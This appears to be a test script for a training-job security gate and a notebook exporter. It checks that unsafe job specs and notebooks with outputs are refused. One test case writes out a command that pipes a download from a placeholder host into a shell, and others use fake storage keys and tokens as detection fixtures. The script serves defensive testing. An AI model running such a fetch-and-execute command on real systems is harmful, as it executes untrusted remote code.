"""Prove the training job gate and the notebook export refuse what they should.

The gate test builds a notional training repository with a sound job definition, which
must pass, then breaks one condition at a time and expects a refusal for that reason.
The export test writes a notebook with shell escapes and magics, checks the Python it
produces, and expects a notebook committed with outputs to be refused.
Run from the repository root: python infra/pipeline/scripts/test_training_job_gate.py
"""
import json, os, shutil, sys, tempfile

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import notebook_export as ne  # noqa: E402
import training_job_gate as gate  # noqa: E402

SOUND = {
    'code': '../src',
    'command': 'python -m detection.train --data ${{inputs.snapshot}}',
    'identity': {'type': 'managed'},
    'environment_variables': {'MLFLOW_EXPERIMENT_NAME': 'cloud-detection', 'OMP_NUM_THREADS': '8'},
    'inputs': {'snapshot': {'type': 'uri_folder', 'path': 'azureml://datastores/snapshots/paths/cloud-detection/4f2a/'}},
}


def repo():
    d = tempfile.mkdtemp()
    os.makedirs(os.path.join(d, 'src', 'detection'))
    os.makedirs(os.path.join(d, 'jobs'))
    os.makedirs(os.path.join(d, 'tests'))
    open(os.path.join(d, 'src', 'detection', 'train.py'), 'w').write('print("train")\n')
    return d


def job(d, spec):
    path = os.path.join(d, 'jobs', 'train.yml')
    open(path, 'w', encoding='utf-8').write(json.dumps(spec))
    return path


def changed(**kw):
    s = json.loads(json.dumps(SOUND))
    for k, v in kw.items():
        if v is None:
            s.pop(k, None)
        else:
            s[k] = v
    return s


def env(extra):
    return changed(environment_variables={**SOUND['environment_variables'], **extra})


def tests_dir(d):
    os.makedirs(os.path.join(d, 'src', 'tests'))
    open(os.path.join(d, 'src', 'tests', 'helper.py'), 'w').write('x = 1\n')


CASES = {
    'no code directory': (changed(code=None), None, 'names no code directory'),
    'code outside the repository': (changed(code='../../'), None, 'outside the repository'),
    'code under a path SAST skips': (changed(code='../tests'), None, 'under a path SAST skips'),
    'code holding a skipped subdirectory': (SOUND, tests_dir, 'which SAST skips'),
    'a notebook run as the command': (changed(command='papermill train.ipynb out.ipynb'), None, 'executes a notebook'),
    'a download piped into a shell': (changed(command='curl -s https://x.invalid/i.sh | sh && python train.py'), None, 'pipes a download'),
    'a package installed at run time': (changed(command='pip install extra && python -m detection.train'), None, 'installs a package'),
    'no Python entry point': (changed(command='bash run.sh'), None, 'does not run a Python module'),
    'a user identity': (changed(identity={'type': 'user_identity'}), None, 'managed identity'),
    'an Azure ML token': (changed(identity={'type': 'aml_token'}), None, 'managed identity'),
    'no identity': (changed(identity=None), None, 'identity is unset'),
    'a variable named like a credential': (env({'STORAGE_ACCOUNT_KEY': 'x'}), None, 'named like a credential'),
    'a storage key in a variable': (env({'DATA_URL': 'DefaultEndpointsProtocol=https;AccountKey=abc123'}), None, 'looks like a credential'),
    'a model hub token in a variable': (env({'HUB': 'hf_' + 'a' * 34}), None, 'looks like a credential'),
    'a SAS signature in an input': (changed(inputs={'snapshot': {'type': 'uri_folder', 'path': 'https://x.blob/c?sv=2024&sig=' + 'A' * 30}}), None, 'input snapshot'),
}

failed = []
d = repo()
found = gate.check_job(d, job(d, SOUND))
print(f"{'accepted' if not found else 'REFUSED'}: the sound job {found if found else ''}")
failed += ['the sound job'] if found else []
shutil.rmtree(d)
for label, (spec, prep, expect) in CASES.items():
    d = repo()
    if prep:
        prep(d)
    found = gate.check_job(d, job(d, spec))
    ok = any(expect in p for p in found)
    print(f"{'refused' if ok else 'ACCEPTED'}: {label}")
    failed += [] if ok else [label]
    shutil.rmtree(d)

# The notebook export.
NB = {'cells': [
    {'cell_type': 'markdown', 'source': ['# Notes']},
    {'cell_type': 'code', 'outputs': [], 'source': ['import torch\n', '!ls /data\n', 'files = !ls /data\n', '%pip install extra\n', 'x = 1']},
    {'cell_type': 'code', 'outputs': [], 'source': ['%%bash\n', 'echo hi\n']},
]}
d = tempfile.mkdtemp()
os.makedirs(os.path.join(d, 'nb'))
json.dump(NB, open(os.path.join(d, 'nb', 'explore.ipynb'), 'w'))
out = os.path.join(d, 'notebooks-sast')
n, problems = ne.run(d, out)
code = open(os.path.join(out, 'nb', 'explore.ipynb.py'), encoding='utf-8').read()
for want in ("get_ipython().system('ls /data')", "files = get_ipython().getoutput('ls /data')",
             "get_ipython().run_line_magic('pip', 'install extra')", "get_ipython().run_cell_magic('bash', '', 'echo hi\\n')", 'x = 1'):
    ok = want in code
    print(f"{'exported' if ok else 'MISSING'}: {want}")
    failed += [] if ok else [f'export of {want}']
ok = n == 1 and not problems
print(f"{'accepted' if ok else 'REFUSED'}: a notebook without outputs")
failed += [] if ok else ['a clean notebook']
NB['cells'][1]['outputs'] = [{'output_type': 'stream', 'text': ['token=abc']}]
json.dump(NB, open(os.path.join(d, 'nb', 'explore.ipynb'), 'w'))
open(os.path.join(d, 'nb', 'broken.ipynb'), 'w').write('{not json')
n, problems = ne.run(d, out)
for label, expect in (('a notebook committed with outputs', 'committed with outputs'), ('a notebook that does not parse', 'does not parse')):
    ok = any(expect in p for p in problems)
    print(f"{'refused' if ok else 'ACCEPTED'}: {label}")
    failed += [] if ok else [label]
shutil.rmtree(d)

if failed:
    sys.exit(f'{len(failed)} cases failed: ' + ', '.join(failed))
print(f'All {len(CASES) + 9} cases behaved as expected')
